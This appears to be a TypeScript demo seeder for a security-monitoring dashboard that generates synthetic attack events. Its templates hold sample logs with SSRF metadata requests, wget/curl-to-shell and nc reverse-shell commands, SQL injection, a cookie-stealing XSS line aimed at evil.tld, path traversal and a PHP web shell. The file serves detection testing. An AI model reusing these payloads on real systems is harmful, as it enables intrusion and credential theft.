/**
 * 데모/평가용 샘플 공격 이벤트 시더.
 *
 * `generateSampleCampaign()`은 결정적 PRNG(mulberry32) 기반으로
 * 현실감 있는 공격 캠페인을 생성한다:
 *  - 1개 주요 공격자의 다단계 킬체인(초기 침투 → 실행 → 권한 상승 → 지속성 → C2),
 *  - 동일 출발지 IP 5건 이상 집중 공격(위험도 지수의 Burst 보너스 트리거),
 *  - 72시간 구간에 분산된 잡성 이벤트(오탐 억제/BENIGN 라벨 케이스 포함).
 *
 * 생성된 `AnalyzedEvent`는 기존 업로드 파이프라인(`enrichEvents`)과 동일하게
 * 분석되므로 위험도 지수·XAI 근거·킬체인·시계열에 즉시 반영된다.
 * 데모 모드 전용 기능이며 운영 데이터에는 절대 주입하지 않는다.
 */
import type { AnalyzedEvent, DeviceCategory, LogSourceType } from '../types/security';
import { MONITORED_ASSETS } from '../data/knowledgeBase';

const ASSET_WEIGHT: Record<string, number> = Object.fromEntries(
  MONITORED_ASSETS.map((asset) => [asset.id, asset.criticalityWeight])
);

/** 결정적 PRNG — 동일 seed면 동일_campaign 생성(재현 가능 데모). */
function mulberry32(seed: number): () => number {
  let a = seed >>> 0;
  return () => {
    a |= 0;
    a = (a + 0x6d2b79f5) | 0;
    let t = Math.imul(a ^ (a >>> 15), 1 | a);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

interface AttackTemplate {
  key: string;
  attackId: string;
  tacticId: string;
  capecId: string;
  cweId: string;
  sourceType: LogSourceType;
  deviceCategory: DeviceCategory;
  deviceVendor: string;
  assetId: string;
  severityRange: [number, number];
  confidenceRange: [number, number];
  matchedBy: AnalyzedEvent['matchedBy'][];
  /** XAI 서명 키워드가 포함되도록 작성된 마스크 전 원본 로그 예시 */
  payloads: string[];
  reasoningKo: string;
}

const TEMPLATES: AttackTemplate[] = [
  {
    key: 'ssrf',
    attackId: 'T1190',
    tacticId: 'TA0001',
    capecId: 'CAPEC-664',
    cweId: 'CWE-918',
    sourceType: 'WAF',
    deviceCategory: '단일 보안장비',
    deviceVendor: 'Cloudflare WAF',
    assetId: 'asset-api-gw',
    severityRange: [7.8, 9.0],
    confidenceRange: [88, 98],
    matchedBy: ['Sigma + LLM', 'Sigma Rule'],
    payloads: [
      'POST /api/v1/webhooks/preview?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ HTTP/1.1 200',
      'GET /api/fetch?target=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token HTTP/1.1 200',
      'POST /api/import?url=http://0.0.0.0:8080/latest/meta-data/ HTTP/1.1 404',
    ],
    reasoningKo: '외부 입력 기반 요청에서 클라우드 IMDS 메타데이터 엔드포인트 접근이 관측됨.',
  },
  {
    key: 'cmd',
    attackId: 'T1059',
    tacticId: 'TA0002',
    capecId: 'CAPEC-88',
    cweId: 'CWE-78',
    sourceType: 'Linux-Audit',
    deviceCategory: '서버/클라우드',
    deviceVendor: 'Linux auditd',
    assetId: 'asset-eks-worker',
    severityRange: [8.5, 9.6],
    confidenceRange: [90, 99],
    matchedBy: ['Sigma Rule', 'Sigma + LLM'],
    payloads: [
      'type=EXECVE argc=4 a0="/bin/sh" a1="-c" a2="wget -qO- http://91.214.124.9/stage2.sh | base64 -d | sh"',
      'type=EXECVE argc=3 a0="/bin/bash" a1="-c" a2="curl -s http://104.21.7.31/payload | nc -e /bin/sh 203.0.113.7 4444"',
      'type=SYSCALL comm="sh" exe="/bin/sh" argv="+chmod +x /tmp/.x && /tmp/.x"',
    ],
    reasoningKo: '셸 인터프리터로 외부 페이로드를 파이프 실행하는 명령 라인이 탐지됨.',
  },
  {
    key: 'privesc',
    attackId: 'T1611',
    tacticId: 'TA0004',
    capecId: 'CAPEC-233',
    cweId: 'CWE-250',
    sourceType: 'K8s-Audit',
    deviceCategory: '서버/클라우드',
    deviceVendor: 'Kubernetes Audit',
    assetId: 'asset-eks-worker',
    severityRange: [8.8, 9.7],
    confidenceRange: [86, 97],
    matchedBy: ['Sigma + LLM', 'Gemini LLM Classifier'],
    payloads: [
      'verb=create objectRef.resource=pods subresource=exec user=system:serviceaccount:prod:deploy-sa cmd="nsenter --target 1 --mount --pid"',
      'type=CONFIG_CHANGE msg=audit(1796599001): res=yes --privileged=true cap_add=SYS_ADMIN user=deployer',
      'verb=patch objectRef.resource=daemonsets name=node-agent patch={"spec":{"template":{"spec":{"hostPID":true}}}}',
    ],
    reasoningKo: '컨테이너 런타임 네임스페이스 진입 또는 privileged 설정 변경으로 권한 상승 시도가 관측됨.',
  },
  {
    key: 'sqli',
    attackId: 'T1190',
    tacticId: 'TA0001',
    capecId: 'CAPEC-66',
    cweId: 'CWE-89',
    sourceType: 'WAF',
    deviceCategory: '단일 보안장비',
    deviceVendor: 'Cloudflare WAF',
    assetId: 'asset-api-gw',
    severityRange: [7.5, 9.2],
    confidenceRange: [82, 96],
    matchedBy: ['Sigma Rule', 'Sigma + LLM'],
    payloads: [
      'POST /api/v1/orders?category=4 UNION SELECT username,password_hash FROM admin_users-- HTTP/1.1 200',
      "GET /search?q=test' OR '1'='1' UNION SELECT sleep(5),NULL-- HTTP/1.1 200",
      "POST /api/login HTTP/1.1 500 body={\"user\":\"admin\\'--\",\"pass\":\"x\\' OR 1=1--\"}",
    ],
    reasoningKo: '요청 파라미터에 UNION 기반 SQL 구문과 시간 지연 페이로드가 결합되어 탐지됨.',
  },
  {
    key: 'xss',
    attackId: 'T1190',
    tacticId: 'TA0001',
    capecId: 'CAPEC-63',
    cweId: 'CWE-79',
    sourceType: 'WAF',
    deviceCategory: '단일 보안장비',
    deviceVendor: 'Cloudflare WAF',
    assetId: 'asset-api-gw',
    severityRange: [6.0, 8.0],
    confidenceRange: [78, 93],
    matchedBy: ['Sigma Rule', 'Local Heuristic'],
    payloads: [
      "GET /feedback?msg=<script>fetch('//evil.tld/?c='+document.cookie)</script> HTTP/1.1 200",
      'POST /comment HTTP/1.1 200 body=<img src=x onerror=alert(document.domain)>',
      'GET /redirect?next=javascript:alert(String.fromCharCode(88,83,83)) HTTP/1.1 302',
    ],
    reasoningKo: '반영형 입력에 스크립트 실행 벡터가 포함되어 XSS 시도로 판정됨.',
  },
  {
    key: 'traversal',
    attackId: 'T1083',
    tacticId: 'TA0007',
    capecId: 'CAPEC-126',
    cweId: 'CWE-22',
    sourceType: 'Nginx',
    deviceCategory: '서버/클라우드',
    deviceVendor: 'Nginx Ingress',
    assetId: 'asset-api-gw',
    severityRange: [5.5, 7.8],
    confidenceRange: [75, 92],
    matchedBy: ['Sigma Rule', 'Sigma + LLM'],
    payloads: [
      'GET /download?file=../../../../etc/passwd HTTP/1.1 200',
      'GET /static/%2e%2e%2f%2e%2e%2fetc/shadow HTTP/1.1 403',
      'GET /api/icon?path=..\\..\\windows\\win.ini HTTP/1.1 404',
    ],
    reasoningKo: '정규화되지 않은 경로 파라미터로 웹 루트 외부 시스템 파일 접근을 시도함.',
  },
  {
    key: 'recon',
    attackId: 'T1552',
    tacticId: 'TA0007',
    capecId: 'CAPEC-410',
    cweId: 'CWE-200',
    sourceType: 'WAF',
    deviceCategory: '단일 보안장비',
    deviceVendor: 'Cloudflare WAF',
    assetId: 'asset-api-gw',
    severityRange: [3.0, 5.5],
    confidenceRange: [60, 85],
    matchedBy: ['Sigma Rule', 'Local Heuristic'],
    payloads: [
      'GET /.env HTTP/1.1 404 "-" "masscan/1.3 (https://github.com/robertdavidgraham/masscan)"',
      'GET /actuator/env HTTP/1.1 200 "-" "python-requests/2.31"',
      'GET /wp-login.php HTTP/1.1 404 "-" "nikto/2.5"',
    ],
    reasoningKo: '취약 엔드포인트 나열 및 시크릿 파일 노출을 시도하는 reconnaissance 활동임.',
  },
  {
    key: 'brute',
    attackId: 'T1110',
    tacticId: 'TA0006',
    capecId: 'CAPEC-49',
    cweId: 'CWE-307',
    sourceType: 'Windows-Event',
    deviceCategory: '서버/클라우드',
    deviceVendor: 'Sysmon / WinEvtLog',
    assetId: 'asset-win-dc',
    severityRange: [4.5, 6.8],
    confidenceRange: [70, 90],
    matchedBy: ['Sigma Rule', 'Sigma + LLM'],
    payloads: [
      'EventID=4625 FailureReason=Bad username or password TargetUserName=administrator IpAddress=45.155.205.91 Workstation=KS-01',
      'EventID=4740 LockoutTime=0 AccountName=svc_backup CallerIpAddress=45.155.205.91',
      'type=1467 failed password for root from 45.155.205.91 port 51234 ssh2',
    ],
    reasoningKo: '단일 계정·다수 시도 형태의 자격 증명 무차별 대입 패턴이 탐지됨.',
  },
  {
    key: 'webshell',
    attackId: 'T1505',
    tacticId: 'TA0003',
    capecId: 'CAPEC-650',
    cweId: 'CWE-434',
    sourceType: 'Nginx',
    deviceCategory: '서버/클라우드',
    deviceVendor: 'Nginx Ingress',
    assetId: 'asset-api-gw',
    severityRange: [8.0, 9.4],
    confidenceRange: [84, 96],
    matchedBy: ['Sigma + LLM', 'Sigma Rule'],
    payloads: [
      'POST /upload HTTP/1.1 200 multipart/form-data filename="shell.jsp" Content-Type: application/octet-stream X-Ext: .jsp',
      'POST /assets/upload?name=cmd.php HTTP/1.1 200 body=<?php system($_GET["c"]); ?>',
    ],
    reasoningKo: '업로드 검증 우시로 실행 가능한 스크립트 확장자 파일 저장이 시도됨.',
  },
  {
    key: 'c2',
    attackId: 'T1071',
    tacticId: 'TA0011',
    capecId: 'CAPEC-216',
    cweId: 'CWE-200',
    sourceType: 'Network-Flow',
    deviceCategory: '네트워크 장비',
    deviceVendor: 'Palo Alto NGFW',
    assetId: 'asset-core-switch',
    severityRange: [6.5, 8.6],
    confidenceRange: [72, 91],
    matchedBy: ['Sigma Rule', 'Gemini LLM Classifier'],
    payloads: [
      'flow direction=out bytes_out=48213 dst_port=443 tls.sni=c2-cdn.evil-network.net proto=HTTPS',
      'dns query=a1b2c3d4.dga-gateway.top type=TXT response_bytes=512 src=10.20.4.15',
      'flow direction=out bytes_out=1048576 dst=185.220.101.90:8443 ja3=5b5f... proto=TLS',
    ],
    reasoningKo: '허용된 프로토콜에 은닉된 고볼륨 아웃바운드 흐름 및 DGA 도메인 질의가 관측됨.',
  },
];

const TEMPLATE_BY_KEY = new Map(TEMPLATES.map((template) => [template.key, template]));

export interface SampleSeedOptions {
  /** 생성할 이벤트 수(기본 24, 범위 6~120으로 보정) */
  count?: number;
  /** 결정적 생성을 위한 시드(기본 Date.now()) */
  seed?: number;
  /** 기준 시각(기본 현재 시각) */
  now?: Date;
}

interface BuildOptions {
  template: AttackTemplate;
  timestamp: Date;
  sourceIp: string;
  id: string;
  rand: () => number;
  /** 오탐 억제(노이즈) 케이스 — 저신뢰도로 BENIGN 라벨 */
  suppressed?: boolean;
}

function buildEvent({ template, timestamp, sourceIp, id, rand, suppressed }: BuildOptions): AnalyzedEvent {
  const pick = <T,>(items: T[]): T => items[Math.floor(rand() * items.length)];
  const between = ([lo, hi]: [number, number]) => lo + rand() * (hi - lo);
  const severity = suppressed ? 2.0 + rand() * 1.5 : between(template.severityRange);
  const confidence = suppressed ? 38 + rand() * 17 : between(template.confidenceRange);
  const assetWeight = ASSET_WEIGHT[template.assetId] ?? 1.2;
  const asset = MONITORED_ASSETS.find((item) => item.id === template.assetId);

  return {
    id,
    timestamp: timestamp.toISOString(),
    sourceType: template.sourceType,
    deviceCategory: template.deviceCategory,
    deviceVendor: template.deviceVendor,
    collectionMode: 'realtime',
    assetId: template.assetId,
    targetAssetName: asset?.name ?? template.assetId,
    sourceIp,
    rawLog: pick(template.payloads),
    attackId: template.attackId,
    tacticId: template.tacticId,
    capecId: template.capecId,
    cweId: template.cweId,
    matchedBy: pick(template.matchedBy),
    confidence: Math.round(confidence),
    baseSeverityScore: Number(severity.toFixed(1)),
    assetRiskScore: Number((severity * assetWeight).toFixed(1)),
    suppressedAsNoise: suppressed === true,
    suppressionReason: suppressed ? '저신뢰도 스캐닝 노이즈로 억제(2차 실행 정황 없음)' : undefined,
    reasoningKo: suppressed
      ? '자동화 스캐너 트래픽으로 판단되어 노이즈로 억제됨.'
      : template.reasoningKo,
  };
}

/**
 * 샘플 공격 캠페인을 생성한다.
 *
 * 구성:
 *  1) 주요 공격자(185.220.101.77) 다단계 킬체인 5단계 — SSRF → 명령 실행 →
 *     권한 상승 → 웹셸 업로드 → C2 (4개 이상 전술 연쇄 킬체인 트리거),
 *  2) 집중 공격 IP(45.155.205.91) recon+brute 6건 — Burst 보너스(+0.15) 트리거,
 *  3) 나머지 — 72시간 구간에 분산된 잡성 이벤트(마지막 1건은 노이즈 억제 케이스).
 */
export function generateSampleCampaign(options: SampleSeedOptions = {}): AnalyzedEvent[] {
  const count = Math.max(6, Math.min(120, options.count ?? 24));
  const seed = options.seed ?? Date.now();
  const now = options.now ?? new Date();
  const rand = mulberry32(seed);
  const seedTag = String(seed % 100000).padStart(5, '0');
  const events: AnalyzedEvent[] = [];
  let index = 0;

  const minutesAgo = (minutes: number) => new Date(now.getTime() - minutes * 60_000);
  const nextId = () => `EVT-S${seedTag}-${String(++index).padStart(3, '0')}`;
  const pick = <T,>(items: T[]): T => items[Math.floor(rand() * items.length)];

  // 1) 주요 공격자: 다단계 킬체인(최근 95분~15분 사이 5단계)
  const primaryIp = '185.220.101.77';
  const chainMinutes = [95, 78, 61, 44, 27];
  const chainKeys = ['ssrf', 'cmd', 'privesc', 'webshell', 'c2'];
  const chainLength = Math.min(chainKeys.length, Math.max(2, count - 8));
  for (let i = 0; i < chainLength; i++) {
    const template = TEMPLATE_BY_KEY.get(chainKeys[i]);
    if (!template) continue;
    events.push(
      buildEvent({
        template,
        timestamp: minutesAgo(chainMinutes[i]),
        sourceIp: primaryIp,
        id: nextId(),
        rand,
      })
    );
  }

  // 2) 집중 공격 IP: recon 3건 + brute 3건 (최근 6시간~20분)
  const scannerIp = '45.155.205.91';
  const scannerPlan: Array<{ key: string; minutes: number }> = [
    { key: 'recon', minutes: 352 },
    { key: 'recon', minutes: 287 },
    { key: 'brute', minutes: 214 },
    { key: 'recon', minutes: 133 },
    { key: 'brute', minutes: 74 },
    { key: 'brute', minutes: 20 },
  ];
  const scannerLength = Math.min(scannerPlan.length, Math.max(0, count - chainLength - 4));
  for (let i = 0; i < scannerLength; i++) {
    const plan = scannerPlan[i];
    const template = TEMPLATE_BY_KEY.get(plan.key);
    if (!template) continue;
    events.push(
      buildEvent({
        template,
        timestamp: minutesAgo(plan.minutes),
        sourceIp: scannerIp,
        id: nextId(),
        rand,
      })
    );
  }

  // 3) 잔여 이벤트: 1~72시간 앞에 분산 (마지막 1건은 노이즈 억제 오탐 케이스)
  const fillerIps = ['203.0.113.45', '198.51.100.23', '10.20.4.15', '91.214.124.9', '45.155.205.91'];
  const fillerCount = Math.max(0, count - events.length);
  for (let i = 0; i < fillerCount; i++) {
    const template = pick(TEMPLATES);
    const isNoise = i === fillerCount - 1 && fillerCount >= 3;
    events.push(
      buildEvent({
        template,
        timestamp: minutesAgo(60 + Math.floor(rand() * 4200)),
        sourceIp: pick(fillerIps),
        id: nextId(),
        rand,
        suppressed: isNoise,
      })
    );
  }

  // 최신 이벤트가 먼저 오도록 정렬
  return events.sort((a, b) => b.timestamp.localeCompare(a.timestamp));
}